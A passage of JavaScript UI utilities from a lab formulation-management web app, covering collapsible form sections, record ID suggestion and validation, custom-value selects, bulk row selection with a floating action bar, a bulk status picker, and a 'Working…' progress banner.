  return `<label class="fl-ex-libtoggle"><input type="checkbox" ${hideOn ? 'checked' : ''} onchange="${handler}(this.checked)" /> Hide the ${nIn} already in your library</label>`;
}

// Ticking an example that's already in the library: say once per picker
// session that it adds a second copy (the tick itself still goes through).
let _flExDupWarned = false;
function flExWarnIfInLib(ex, idx, nowSelected) {
  if (!nowSelected || _flExDupWarned || !flExInLib(ex, idx)) return;
  _flExDupWarned = true;
  if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.4f857376c7", { defaultValue: "\"{{p0}}\" is already in your library. Importing it adds a second copy.", p0: ex.name }) : (`"${ex.name}" is already in your library. Importing it adds a second copy.`)));
}
function flExResetSession() { _flExDupWarned = false; }

// Collapsible form section (build 32f; first used by New Formula Details in
// 32d). `bodyHtml` is placed as-is inside .fl-fold-body, so pass a
// <div class="form-grid"> when the section holds grid fields. `hint` lists
// what's inside and shows only while collapsed. Open state is decided by the
// caller (usually "open when any field inside already holds a value").
function flFoldHtml(id, title, hint, open, bodyHtml) {
  return `<section class="fl-fold${open ? '' : ' collapsed'}" id="${id}">
      <button type="button" class="fl-fold-h" onclick="flToggleFold(this)" aria-expanded="${open ? 'true' : 'false'}" aria-controls="${id}-body">
        <span class="sec-caret" aria-hidden="true"><span class="fl-tri fl-tri-down"></span></span>
        <span class="section-title">${title}</span>
        <span class="fl-fold-hint">${hint}</span>
      </button>
      <div class="fl-fold-body" id="${id}-body">${bodyHtml}</div>
    </section>`;
}

function _flSetFold(sec, open, focus) {
  if (!sec) return;
  sec.classList.toggle('collapsed', !open);
  sec.querySelector(':scope > .fl-fold-h')?.setAttribute('aria-expanded', open ? 'true' : 'false');
  if (open && focus) sec.querySelector(':scope > .fl-fold-body :is(input:not([type=hidden]), select, textarea)')?.focus();
}

// Header click: flip, and put the cursor in the first field when opening.
function flToggleFold(btn) {
  const sec = btn && btn.closest('.fl-fold');
  if (sec) _flSetFold(sec, sec.classList.contains('collapsed'), true);
}

// Open a section by id without moving focus (tour steps, error reveals).
function flOpenFold(id) { _flSetFold(document.getElementById(id), true, false); }

// Render the UID input field for create/edit modals.
// When `opts.parentUid` is set, the suggested ID is a child of that
// parent (e.g. `BTCH-004-A` or `SAMP-0006.1`) using `opts.childSep`
// ('-' for derived batches, '.' for sample replicates). The data
// attributes are persisted so the ↻ Suggest button can regenerate
// the next-available child suffix without re-rendering the modal.
function uidFieldHtml(prefix, list, existingUid, opts) {
  const parentUid = opts && opts.parentUid ? opts.parentUid : '';
  const childSep  = opts && opts.childSep  ? opts.childSep  : '-';
  // opts.suggest: a draft's typed ID (a form reopened after a cancelled
  // confirm) — pre-filled but still editable, unlike a saved record's ID (32w).
  const suggested = existingUid || (opts && opts.suggest)
    || (parentUid ? genChildUid(parentUid, list, childSep) : genUid(prefix, list));
  const isEdit = !!existingUid;
  const dataAttrs = isEdit
    ? 'readonly'
    : `data-prefix="${prefix}"${parentUid ? ` data-parent-uid="${esc(parentUid)}" data-child-sep="${esc(childSep)}"` : ''}`;
  const hint = isEdit
    ? flMsg('ui.util.uid_locked', null, "⊘ ID is locked after creation")
    : (parentUid
        ? `<span class="fl-edit" aria-hidden="true"></span> Suggested as a child of <strong>${esc(parentUid)}</strong> · editable · must be unique`
        : '<span class="fl-edit" aria-hidden="true"></span> Auto-suggested · editable · must be unique across all records');
  // Inline (the formula form's top row, 2026-10-20): a normal form-group beside the Name, the hint as a tip.
  if (opts && opts.inline) {
    return `
    <div class="form-group fl-uid-inline">
      <label for="modal-uid">ID <span class="ff-tip" data-tip="${isEdit ? 'Locked after creation' : 'Auto-suggested, editable, must be unique across all records'}" aria-hidden="true">ⓘ</span></label>
      <div style="display:flex;gap:6px;align-items:stretch">
        <input id="modal-uid" value="${esc(suggested)}" ${dataAttrs} placeholder="${prefix}-0001"
          style="font-family:ui-monospace,monospace;font-size:13px;flex:1;min-width:0;background:${isEdit?'var(--dk-raised, #f1f5f9)':'var(--dk-surface, #fff)'};color:${isEdit?'var(--text-muted)':'var(--text)'}${isEdit?';cursor:not-allowed':''}" />
        ${!isEdit ? `<button type="button" class="btn btn-secondary btn-sm" onclick="regenerateSuggestedUid()" data-tip="${flMsg('ui.util.uid_suggest_another', null, "Suggest another ID")}" aria-label="${flMsg('ui.util.uid_suggest_another', null, "Suggest another ID")}" style="height:38px;padding:0 9px"><span class="fl-ar fl-redo"></span></button>` : ''}
      </div>
    </div>`;
  }
  // Compact (build 31w, Add Ingredient): one quiet line. The ID is
  // auto-suggested, so it shouldn't take the form's most prominent box above
  // the Name the user actually types.
  if (opts && opts.compact) {
    return `
    <div class="form-group span-2" style="display:flex;flex-direction:row;align-items:center;justify-content:flex-start;gap:8px;flex-wrap:wrap;margin-bottom:0;text-align:left">
      <label for="modal-uid" style="margin:0;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.04em">ID</label>
      <input id="modal-uid" value="${esc(suggested)}" ${dataAttrs} placeholder="${prefix}-0001"
        style="font-family:ui-monospace,monospace;font-size:13px;width:160px;background:${isEdit?'var(--dk-raised, #f1f5f9)':'var(--dk-surface, #fff)'};color:${isEdit?'var(--text-muted)':'var(--text)'}${isEdit?';cursor:not-allowed':''}" />
      ${!isEdit ? `<button type="button" class="btn btn-secondary btn-sm" onclick="regenerateSuggestedUid()" data-tip="Suggest another ID" style="white-space:nowrap;height:38px"><span class="fl-ar fl-redo"></span> Suggest</button>` : ''}
      <span style="font-size:11px;color:var(--text-muted)">${isEdit ? 'locked after creation' : 'auto-suggested · editable · must be unique'}</span>
    </div>`;
  }
  return `
    <div class="form-group span-2" style="background:${isEdit?'var(--dk-subtle, #f8fafc)':'var(--dk-blue-bg, #eff6ff)'};border:1px solid ${isEdit?'var(--border)':'#bfdbfe'};border-radius:8px;padding:10px 12px">
      <label style="color:${isEdit?'var(--text-muted)':'var(--primary)'}">Unique ID${isEdit?'':' *'}</label>
      <div style="display:flex;gap:6px;align-items:stretch;margin-top:4px">
        <input id="modal-uid"
          value="${esc(suggested)}"
          ${dataAttrs}
          placeholder="${prefix}-0001"
          style="font-family:monospace;font-size:13px;flex:1;padding:6px 10px;border:1px solid ${isEdit?'var(--border)':'#93c5fd'};border-radius:10px;background:${isEdit?'var(--dk-raised, #f1f5f9)':'var(--dk-surface, #fff)'};color:${isEdit?'var(--text-muted)':'var(--text)'}${isEdit?';cursor:not-allowed':''}" />
        ${!isEdit ? `<button type="button" class="btn btn-secondary btn-sm" onclick="regenerateSuggestedUid()" title="Suggest another ID" style="white-space:nowrap"><span class="fl-ar fl-redo"></span> Suggest</button>` : ''}
      </div>
      <div style="font-size:11px;margin-top:4px;color:${isEdit?'var(--text-muted)':'var(--dk-blue-fg, #2563eb)'}">${hint}</div>
    </div>`;
}

// Regenerate the suggested UID. If the input carries data-parent-uid,
// we suggest the next available child suffix (skipping any taken in
// the meantime); otherwise we fall back to the canonical top-level
// counter.
function regenerateSuggestedUid() {
  const input = document.getElementById('modal-uid');
  if (!input) return;
  const prefix = input.dataset.prefix;
  const map = { PROJ: db.projects, ING: db.ingredients, FORM: db.formulations, BATCH: db.batches, SAMP: db.samples, TEST: db.testResults, TMPL: db.templates, PARAM: db.parameters, EQP: db.equipment, SUP: db.suppliers || [], CLI: db.clients || [] };
  const list = map[prefix] || [];
  const parentUid = input.dataset.parentUid;
  const childSep  = input.dataset.childSep || '-';
  input.value = parentUid ? genChildUid(parentUid, list, childSep) : genUid(prefix, list);
  input.style.borderColor = 'var(--dk-blue-line, #93c5fd)';
}

// Validate a UID: returns error string or null if OK
function validateUid(uid, excludeInternalId) {
  if (!uid) return flMsg('ui.util.uid_required', null, "Unique ID is required.");
  if (!/^[A-Za-z0-9_-]+$/.test(uid)) return flMsg('ui.util.uid_chars', null, "ID may only contain letters, digits, hyphens, and underscores.");
  // Equipment, Test Methods and Suppliers were missing here, so a typed ID
  // that already existed in those collections saved as a duplicate (32s).
  const all = [...db.projects, ...db.ingredients, ...db.formulations, ...db.batches, ...db.samples, ...db.testResults, ...db.templates,
    ...(db.equipment || []), ...(db.parameters || []), ...(db.suppliers || []), ...(db.clients || [])];
  // Re-saving a record under the ID it already has never blocks, even if older
  // data carries a duplicate elsewhere.
  const self = excludeInternalId ? all.find(x => x.id === excludeInternalId) : null;
  if (self && self.uid === uid) return null;
  const dup = all.find(x => x.uid === uid && x.id !== excludeInternalId);
  if (dup) return `ID "${uid}" is already used by another record.`;
  return null;
}




// onChangeExtra (optional): a JS snippet appended to the select's onchange and
// the custom-input's oninput, so a caller can live-react to the resolved value
// (e.g. redraw a preview) without rebuilding the select. Empty by default →
// existing callers are unaffected.
function otherSelectHtml(id, options, currentVal, onChangeExtra) {
  // An empty value with no blank option used to fall through to the FIRST
  // option, so a new project saved Priority "High" / Phase "Concept" and a new
  // instrument "Mixing & dispersion" without anyone choosing it; editing a
  // record that had none wrote it in too. Empty now shows "— Select —" (32l).
  // Option text is escaped: the grade list carries every grade already used
  // in the workspace, so a teammate's or an imported grade is data, not HTML.
  if (!currentVal && !options.includes('')) options = ['', ...options];
  const inList = options.includes(currentVal);
  const isOther = !!currentVal && !inList;
  const extra = onChangeExtra ? ';' + onChangeExtra : '';
  // The list opens as the app's own menu, not the system's (data-fl-form-dd, flEnhanceFormSelects).
  if (typeof flEnhanceFormSelects === 'function' && typeof setTimeout === 'function') setTimeout(flEnhanceFormSelects, 0);
  return `
    <select id="${id}" data-fl-form-dd onchange="toggleOtherInput('${id}')${extra}">
      ${options.map(o => `<option value="${esc(o)}" ${currentVal === o ? 'selected' : ''}>${o ? esc(o) : '— Select —'}</option>`).join('')}
      <option value="__other__" ${isOther ? 'selected' : ''}>Other…</option>
    </select>
    <div id="${id}-other-wrap" style="margin-top:6px;display:${isOther ? 'block' : 'none'}">
      <input id="${id}-other" value="${isOther ? esc(currentVal) : ''}" placeholder="Specify custom value…" style="width:100%"${onChangeExtra ? ` oninput="${onChangeExtra}"` : ''} />
      <div style="font-size:11px;color:var(--dk-amber-fg, #d97706);margin-top:3px"><span class="fl-warn" aria-hidden="true"></span> Custom value — not in standard list</div>
    </div>`;
}

function toggleOtherInput(id) {
  const sel = document.getElementById(id);
  const wrap = document.getElementById(id + '-other-wrap');
  if (wrap) wrap.style.display = sel && sel.value === '__other__' ? 'block' : 'none';
}

function getSelectOrOther(id) {
  const sel = document.getElementById(id);
  if (!sel) return '';
  if (sel.value === '__other__') return (document.getElementById(id + '-other')?.value || '').trim();
  return sel.value;
}

// ---- Bulk multi-select helpers ----
function bulkCheckboxTh(tbodyId) {
  return `<th class="bulk-check-col"><input type="checkbox" class="bulk-all-cb" title="Select all" onchange="bulkSelectAll(this,'${tbodyId}')" /></th>`;
}
// stopProp=true adds onclick stopPropagation to the checkbox — needed when the
// WHOLE ROW carries an onclick (e.g. the inventory engine's navigate-on-row),
// else clicking the box bubbles to the row and navigates away instead of
// selecting. Views that navigate from a specific cell (not the <tr>) don't need it.
function bulkCheckboxTd(itemId, tbodyId, checked, stopProp) {
  const stop = stopProp ? ' onclick="event.stopPropagation()"' : '';
  return `<td class="bulk-check-col"><input type="checkbox" class="bulk-row-cb" value="${itemId}"${checked ? ' checked' : ''}${stop} onchange="bulkCbChange('${tbodyId}')" /></td>`;
}
// Views that keep their OWN persistent selection array (e.g. Formulas'
// _fCompareIds, which must survive its Analyze re-renders) register a syncer
// keyed by tbody id. It's called with the current selected ids whenever the
// SHARED selection changes (row-click, select-all, clear), so that array can't
// drift out of sync with the checkboxes.
const _bulkSelHooks = {};
function registerBulkSelHook(tbodyId, fn) { _bulkSelHooks[tbodyId] = fn; }
function _fireBulkSelHook(tbodyId) {
  const fn = _bulkSelHooks[tbodyId];
  if (fn) { try { fn(getBulkSelected(tbodyId)); } catch (e) { /* non-fatal */ } }
}

// Mirror each row's checkbox state onto a .row-selected class on its <tr> so the
// blue selection outline (styles.css) tracks every selection path — header
// select-all, individual checkbox, and the shared row-click model alike.
//
// Also tag the top/bottom rows of each contiguous run (.sel-run-top /
// .sel-run-bottom) so a run reads as ONE outlined box. We can't do this with a
// CSS `+`/`:has()` adjacency rule because some tables (Test Reports) interleave
// a hidden detail <tr> between data rows, which breaks sibling adjacency. Walk
// the SELECTABLE rows in order instead — non-selectable rows (detail/expand,
// group headers) are skipped, so consecutive checked rows group correctly.
function _bulkSyncRowSel(tbody) {
  if (!tbody) return;
  const cbs = [...tbody.querySelectorAll('.bulk-row-cb')];
  let prevSelected = false, lastSelectedTr = null;
  cbs.forEach(cb => {
    const tr = cb.closest('tr');
    if (!tr) return;
    tr.classList.remove('sel-run-top', 'sel-run-bottom');
    const selected = cb.checked;
    tr.classList.toggle('row-selected', selected);
    if (selected) {
      if (!prevSelected) tr.classList.add('sel-run-top');   // first of a run
      lastSelectedTr = tr;
    } else if (prevSelected && lastSelectedTr) {
      lastSelectedTr.classList.add('sel-run-bottom');        // run just ended
    }
    prevSelected = selected;
  });
  if (prevSelected && lastSelectedTr) lastSelectedTr.classList.add('sel-run-bottom');  // trailing run
}
function bulkSelectAll(allCb, tbodyId) {
  const tbody = document.getElementById(tbodyId);
  if (!tbody) return;
  tbody.querySelectorAll('.bulk-row-cb').forEach(cb => { cb.checked = allCb.checked; });
  _bulkSyncRowSel(tbody);
  _fireBulkSelHook(tbodyId);
  _bulkUpdateBar(tbodyId);
}
function bulkCbChange(tbodyId) {
  const tbody = document.getElementById(tbodyId);
  if (!tbody) return;
  const all = [...tbody.querySelectorAll('.bulk-row-cb')];
  const checked = all.filter(cb => cb.checked);
  const allCb = tbody.closest('table')?.querySelector('.bulk-all-cb');
  if (allCb) {
    allCb.checked = checked.length === all.length && all.length > 0;
    allCb.indeterminate = checked.length > 0 && checked.length < all.length;
  }
  _bulkSyncRowSel(tbody);
  _fireBulkSelHook(tbodyId);
  _bulkUpdateBar(tbodyId);
}
function getBulkSelected(tbodyId) {
  const tbody = document.getElementById(tbodyId);
  if (!tbody) return [];
  return [...tbody.querySelectorAll('.bulk-row-cb:checked')].map(cb => cb.value);
}
function bulkClearAll(tbodyId) {
  const tbody = document.getElementById(tbodyId);
  if (!tbody) return;
  tbody.querySelectorAll('.bulk-row-cb').forEach(cb => { cb.checked = false; });
  const allCb = tbody.closest('table')?.querySelector('.bulk-all-cb');
  if (allCb) { allCb.checked = false; allCb.indeterminate = false; }
  _bulkSyncRowSel(tbody);
  _fireBulkSelHook(tbodyId);
  _bulkUpdateBar(tbodyId);
}
// Group-view "select all in group": toggles every selectable card in the group
// the header checkbox sits in (its enclosing [data-fl-group]). Any card unticked
// → select the whole group; all ticked → clear them. bulkCbChange re-syncs the
// bulk bar, row outlines and the header tri-state.
function flGroupSelectToggle(cb, regionId) {
  const col = cb && cb.closest('[data-fl-group]');
  if (!col) return;
  const cbs = [...col.querySelectorAll('.bulk-row-cb')];
  if (!cbs.length) return;
  const target = !cbs.every(c => c.checked);
  cbs.forEach(c => { c.checked = target; });
  if (typeof bulkCbChange === 'function') bulkCbChange(regionId);
}
// Reflect each group's selection on its header checkbox: checked when the whole
// group is selected, indeterminate (dash) when some, empty when none. Called from
// _bulkUpdateBar so it stays right on both card toggles and re-renders. No-op for
// table regions (no [data-fl-group] there).
function _flSyncGroupHeadCbs(region) {
  if (!region || !region.querySelectorAll) return;
  region.querySelectorAll('[data-fl-group]').forEach(col => {
    const head = col.querySelector('.fl-group-all-cb');
    if (!head) return;
    const cbs = [...col.querySelectorAll('.bulk-row-cb')];
    const checked = cbs.filter(c => c.checked).length;
    head.checked = cbs.length > 0 && checked === cbs.length;
    head.indeterminate = checked > 0 && checked < cbs.length;
  });
}
function _bulkUpdateBar(tbodyId) {
  const ids = getBulkSelected(tbodyId);
  _flSyncGroupHeadCbs(document.getElementById(tbodyId));   // keep group-header checkboxes in tri-state
  // Feed any "selection count" pills tied to this table (e.g. the Test Reports
  // Compare / Stability top-bar buttons) so it's visible they act on the
  // selection. Done before the bar-null bailout so it works regardless.
  document.querySelectorAll('[data-selcount="' + tbodyId + '"]').forEach(el => {
    el.textContent = ids.length ? String(ids.length) : '';
    const host = el.closest('button');
    if (host) host.classList.toggle('has-sel', ids.length > 0);
  });
  const bar = document.getElementById('bulk-bar-' + tbodyId);
  if (!bar) return;
  const countEl = bar.querySelector('.bulk-count');
  if (countEl) countEl.textContent = flMsg('ui.util.selected_count', { p0: ids.length }, '{{p0}} selected');
  bar.style.display = ids.length > 0 ? 'flex' : 'none';
  // The bar floats over the table (fixed to the bottom); flag <body> so the table
  // gets scroll runway to clear it, and drop any open Export menu when emptied.
  document.body.classList.toggle('has-bulk-selection', !!document.querySelector('.bulk-row-cb:checked'));
  _bulkMakeRoom(tbodyId, bar, ids.length > 0);
  if (!ids.length) {
    if (typeof _closeBulkExportMenus === 'function') _closeBulkExportMenus();
    // Selection fully cleared → forget the range anchor so the NEXT Shift-click
    // starts fresh instead of extending from a stale, long-gone click.
    if (typeof _flResetRowAnchor === 'function') _flResetRowAnchor();
  }
}
// The floating bar sits over the bottom of the list (Jun, 2026-09-25: "in card
// mode the middle two cards can't both be selected, the action box covers it").
// Two fixes, for every list and view mode:
//  1. runway — the list's own scroller (whatever element it is: the table
//     region, the cards region, or the page) gets bottom padding the bar's
//     height while the bar shows, so the last row can always scroll clear;
//  2. nudge — if the row/card just ticked now sits under the bar, scroll it up
//     just enough, which also clears its neighbours in the same row.
let _bulkLastCb = null;
if (typeof document !== 'undefined') document.addEventListener('change', (e) => {
  if (e.target && e.target.classList && e.target.classList.contains('bulk-row-cb')) _bulkLastCb = e.target;
}, true);
function _bulkScroller(el) {
  for (let n = el; n && n !== document.body; n = n.parentElement) {
    const oy = getComputedStyle(n).overflowY;
    if ((oy === 'auto' || oy === 'scroll') && n.scrollHeight > n.clientHeight + 1) return n;
  }
  return document.getElementById('content');
}
function _bulkMakeRoom(tbodyId, bar, shown) {
  const region = document.getElementById(tbodyId);
  if (!region) return;
  const sc = _bulkScroller(region);
  if (!sc) return;
  // Only while the bar is actually on screen: a selection kept under a hidden
  // bar (Formula Analysis open over the list, a view mode without the bar) left
  // 88px of dead space at the bottom of the page (Jun, build 31f).
  if (!shown || !bar.getClientRects().length) { sc.classList.remove('fl-bulk-runway'); return; }
  sc.classList.add('fl-bulk-runway');
  // The checkbox just ticked (recorded by a capture listener: Safari doesn't
  // focus a clicked checkbox, so document.activeElement can't be trusted).
  const act = _bulkLastCb;
  const row = act && act.isConnected && region.contains(act) ? (act.closest('tr, [data-row-id]') || act) : null;
  if (!row) return;
  const barTop = bar.getBoundingClientRect().top, rb = row.getBoundingClientRect().bottom;
  if (rb > barTop - 8) sc.scrollBy({ top: rb - barTop + 16, behavior: 'smooth' });
}
// deleteCall is optional — pass a falsy value (e.g. the LAB tables) to omit the
// Delete Selected button entirely. When present, holding Shift turns it into a
// no-confirm "Delete Now" (the button label swaps via body.fl-shift-held).
function _bulkBarHtml(tbodyId, deleteCall, extraHtml) {
  let deleteBtn = '';
  if (deleteCall) {
    const confirmedCall = deleteCall.replace(/\(\s*\)\s*$/, '(true)');   // bulkDeleteX() → bulkDeleteX(true)
    deleteBtn = `<button class="btn btn-danger btn-sm bulk-delete-btn" onclick="event.shiftKey?(${confirmedCall}):(${deleteCall})"><span class="fl-cross" aria-hidden="true"></span> <span class="del-label">Delete<span class="bulk-del-word"> Selected</span></span><span class="del-label-now">Delete Now</span></button>`;
  }
  return `<div id="bulk-bar-${tbodyId}" class="bulk-bar"${deleteCall ? ` data-bulk-delete="${deleteCall}"` : ''}>
    <span class="bulk-count"></span>
    <div class="bulk-bar-actions">
      ${extraHtml || ''}
      ${deleteBtn}
    </div>
    <button class="bulk-clear-x" onclick="bulkClearAll('${tbodyId}')" title="Clear selection${deleteCall ? ' (Shift+Delete removes the selected rows)' : ''}" aria-label="Clear selection">✕</button>
  </div>`;
}

// Shared "Export…" / "⋯ More" menu for the bulk bar. `items` = [{icon, label, onclick}].
// Opens through the one dropdown engine (js/fl-dropdown.js, flDropdownToggle): an
// action menu, titles only (the old per-row icons are dropped), and it opens above
// the button because the bar is pinned to the bottom. The rows live in a registry
// keyed by their content, so a re-render reuses the same entry.
const _flBulkMenus = {};
function _bulkMenuHtml(btnInner, items) {
  const rows = (items || []).map(it => ({ label: String(it.label || ''), html: /</.test(String(it.label || '')), onclick: it.onclick }));
  const sig = rows.map(r => r.label + '\u0001' + r.onclick).join('\u0002');
  let h = 0; for (let i = 0; i < sig.length; i++) h = (h * 31 + sig.charCodeAt(i)) | 0;
  const key = 'm' + (h >>> 0).toString(36);
  _flBulkMenus[key] = rows;
  return `<span class="bulk-export-wrap">` +
    `<button class="btn btn-secondary btn-sm bulk-export-btn" onclick="_toggleBulkExportMenu(event, '${key}')" aria-haspopup="menu" aria-expanded="false">${btnInner}</button>` +
    `</span>`;
}
function bulkExportMenuHtml(items) {
  const exportIcon = (typeof ICON !== 'undefined' && ICON.export) ? ICON.export : '';
  return _bulkMenuHtml(`${exportIcon} Export…`, items);
}
// Generic overflow menu — folds a bulk bar's secondary actions behind a single
// "⋯ More" button so the island stays short. Same menu as Export.
function bulkMoreMenuHtml(items) {
  return _bulkMenuHtml(`<span style="font-size:17px;line-height:0;letter-spacing:1px;position:relative;top:3px">⋯</span> More`, items);
}
function _toggleBulkExportMenu(evt, key) {
  if (typeof flDropdownToggle !== 'function') return;
  flDropdownToggle(evt, { style: { kind: 'action' }, rows: _flBulkMenus[key] || [], align: 'left' });
}
function _closeBulkExportMenus() {
  // Only a menu the bulk bar opened (Export / More): emptying the selection used to close ANY open dropdown, e.g. the
  // Columns menu while its Folder tree switch redrew the Documents page (12 Dec).
  if (typeof flDropdownClose === 'function' && document.querySelector('.bulk-bar [aria-expanded="true"]')) flDropdownClose(true);
}

// Shared bulk "Set status" picker — opens a modal with a status dropdown,
// commits the chosen status to every selected row when the user clicks
// the primary action button. Each calling view owns its own status list
// and update function so the picker is entity-agnostic.
//
// Implementation note: uses showModal's onSave callback (3rd arg) plus
// the new submitLabel option (6th arg) so the modal has exactly ONE
// primary action button — the canonical pattern. An earlier version
// embedded its own Cancel/Apply row inside the body, which collided
// with showModal's stock footer and let users click a phantom "Save"
// that did nothing.
//
// Args:
//   tbodyId      — table body id (used by getBulkSelected)
//   entityLabel  — human label for the toast ("sample", "batch", "formula")
//   statuses     — array of valid status strings for this entity
//   updateFn     — (id, patch) => void  e.g. (id, { status }) => updateSample(id, { status })
//   renderFn     — re-renders the list view after the patch loop finishes
//
// Used by bulkSetSamplesStatus / bulkSetBatchesStatus / bulkSetFormulationsStatus.
function bulkSetStatusPicker(tbodyId, entityLabel, statuses, updateFn, renderFn) {
  // tbodyId may also be the id list itself (Columns view's selection, 38a).
  const ids = Array.isArray(tbodyId) ? tbodyId.slice() : getBulkSelected(tbodyId);
  if (!ids.length) return;
  if (typeof showModal !== 'function') return;
  const opts = statuses.map(s => `<option value="${esc(s)}">${esc(s)}</option>`).join('');
  const n = ids.length;
  const noun = entityLabel + (n === 1 ? '' : 's');
  const onSave = () => {
    const sel = document.getElementById('bulk-status-picker-val');
    const status = sel ? sel.value : '';
    if (!status) return false;  // validation: keep modal open
    let committed = 0;
    for (const id of ids) {
      try { updateFn(id, { status }); committed++; } catch (e) { console.warn('[bulkSetStatus]', e); }
    }
    if (typeof toast === 'function') {
      const tNoun = entityLabel + (committed === 1 ? '' : 's');
      toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.996f98798e", { defaultValue: "Updated {{p0}} {{p1}} to \"{{p2}}\"", p0: committed, p1: tNoun, p2: status }) : (`Updated ${committed} ${tNoun} to "${status}"`)));
    }
    if (typeof renderFn === 'function') renderFn();
  };
  showModal(
    (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.dialog.modal.33cc62c69b", { defaultValue: "Set status — {{p0}} {{p1}}", p0: n, p1: noun }) : (`Set status — ${n} ${noun}`)),
    (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.dialog.modal.cee7489eef", { defaultValue: "<div style=\"margin-bottom:12px;font-size:13px;color:var(--text);line-height:1.5\"> Apply a status to <strong>{{p0}}</strong> selected {{p1}}. Existing values are overwritten; this can't be undone without editing each record (or restoring from Trash if you'd rather start fresh). </div> <label style=\"font-size:12px;font-weight:600;color:var(--dk-text-3, #475569);display:block;margin-bottom:4px\">Status</label> <select id=\"bulk-status-picker-val\" style=\"width:100%;padding:7px 10px;border:1px solid var(--border);border-radius:10px;font-size:13.5px\"> {{p2}} </select>", p0: n, p1: esc(noun), p2: opts }) : (`
      <div style="margin-bottom:12px;font-size:13px;color:var(--text);line-height:1.5">
        Apply a status to <strong>${n}</strong> selected ${esc(noun)}. Existing values are overwritten;
        this can't be undone without editing each record (or restoring from Trash if you'd rather start fresh).
      </div>
      <label style="font-size:12px;font-weight:600;color:var(--dk-text-3, #475569);display:block;margin-bottom:4px">Status</label>
      <select id="bulk-status-picker-val" style="width:100%;padding:7px 10px;border:1px solid var(--border);border-radius:10px;font-size:13.5px">
        ${opts}
      </select>
    `)),
    onSave,
    /* wide */ false,
    /* onCancel */ null,
    /* submitLabel */ (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.dialog.modal.bb28921796", { defaultValue: "Apply to {{p0}}", p0: n }) : (`Apply to ${n}`))
  );
}

/* ============================================================
 * "Working…" indicator — a small bottom-right banner with a beaker that
 * rotates smoothly (180°/second) plus a label. For load/save actions that can
 * run long (e.g. analyzing 500 formulas). Reference-counted so concurrent ops
 * share one banner, and shown only after a short delay so quick actions never
 * flash it.
 *
 * Usage:
 *   flWorkingShow('Analyzing…'); … ; flWorkingHide();             // manual pair
 *   await withWorking(() => doAsyncThing(), 'Saving…');           // async wrapper
 *   await withWorkingSync(() => heavyBlockingThing(), 'Working…');// sync work,
 *       deferred two frames so the banner paints before the main thread blocks
 * ============================================================ */
var _flWorkCount = 0, _flWorkEl = null, _flWorkShownAt = 0, _flWorkHideTimer = null;
var _FL_WORK_MIN_VISIBLE = 300;   // brief floor so a fast op shows a clean flash, not a sub-frame flicker
function _flWorkEnsure() {
  if (_flWorkEl) return _flWorkEl;
  var el = document.createElement('div');
  el.id = 'fl-working';
  el.className = 'fl-working';
  el.setAttribute('role', 'status');
  el.setAttribute('aria-live', 'polite');
  el.hidden = true;
  el.innerHTML =
    (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.html.template.da35904369", { defaultValue: "<img class=\"fl-working-beaker\" src=\"/icns-svg/formlab-logos/favicon-blue.svg?v=6944d4976d\" alt=\"\" width=\"20\" height=\"20\"><span class=\"fl-working-text\">Working…</span>" }) : ('<img class="fl-working-beaker" src="/icns-svg/formlab-logos/favicon-blue.svg?v=6944d4976d" alt="" width="20" height="20">' +
    '<span class="fl-working-text">Working…</span>'));
  document.body.appendChild(el);
  _flWorkEl = el;
  return el;
}
function _flWorkLabel(label) {
  if (!label) return;
  var el = _flWorkEnsure();
  var t = el.querySelector('.fl-working-text');
  if (t) t.textContent = label;
}
function flWorkingShow(label) {
  _flWorkCount++;
  if (_flWorkHideTimer) { clearTimeout(_flWorkHideTimer); _flWorkHideTimer = null; }  // cancel a pending hide
  var el = _flWorkEnsure();
  _flWorkLabel(label || (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.call.d3c7559d6b", { defaultValue: "Working…" }) : ('Working…')));
  // Show IMMEDIATELY so even fast actions flash it (no up-front delay); a fast op
  // then hides it after the brief min-visible floor below.
  if (el.hidden) { el.hidden = false; _flWorkShownAt = Date.now(); }
}
function flWorkingHide() {
  _flWorkCount = Math.max(0, _flWorkCount - 1);
  if (_flWorkCount > 0) return;             // other operations still running
  if (!_flWorkEl || _flWorkEl.hidden) return;
  // Keep it up for at least _FL_WORK_MIN_VISIBLE so quick ops register as a clean
  // flash instead of an imperceptible flicker; slow ops already exceeded it.
  var wait = Math.max(0, _FL_WORK_MIN_VISIBLE - (Date.now() - _flWorkShownAt));
  if (_flWorkHideTimer) clearTimeout(_flWorkHideTimer);
  _flWorkHideTimer = setTimeout(function () {
    _flWorkHideTimer = null;
    if (_flWorkCount <= 0 && _flWorkEl) {
      _flWorkEl.hidden = true;
      var t = _flWorkEl.querySelector('.fl-working-text');
      if (t) t.textContent = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.call.d3c7559d6b", { defaultValue: "Working…" }) : ('Working…'));    // reset label for next time
    }
  }, wait);
}
// Wrap an async op: shows the banner only if it runs past the delay; always hides.
async function withWorking(fn, label) {
  flWorkingShow(label);
  try { return await fn(); }
  finally { flWorkingHide(); }
}
// Wrap a SYNCHRONOUS heavy op: yields two frames so the banner paints before the
// main thread blocks, then runs fn and hides. Returns a promise.
function withWorkingSync(fn, label) {
  flWorkingShow(label);
  return new Promise(function (resolve, reject) {
    requestAnimationFrame(function () { requestAnimationFrame(function () {
      try { resolve(fn()); }
      catch (e) { reject(e); }
      finally { flWorkingHide(); }
    }); });
  });
}
try {
  if (typeof window !== 'undefined') {
    window.flWorkingShow = flWorkingShow;
    window.flWorkingHide = flWorkingHide;
    window.withWorking = withWorking;
    window.withWorkingSync = withWorkingSync;
  }
} catch (_) {}

function _sfClear(inputId) {
  const inp = document.getElementById(inputId);
  if (!inp) return;
  inp.value = '';
  inp.dispatchEvent(new Event('input', { bubbles: true }));
  inp.focus();
}


// Inline "+N more" that reveals the rest in place (and "show less" again).
// restHtml is the already-escaped markup for the hidden items (it continues
// the visible list, so it usually starts with ", ").
function flMoreInlineHtml(restHtml, n) {
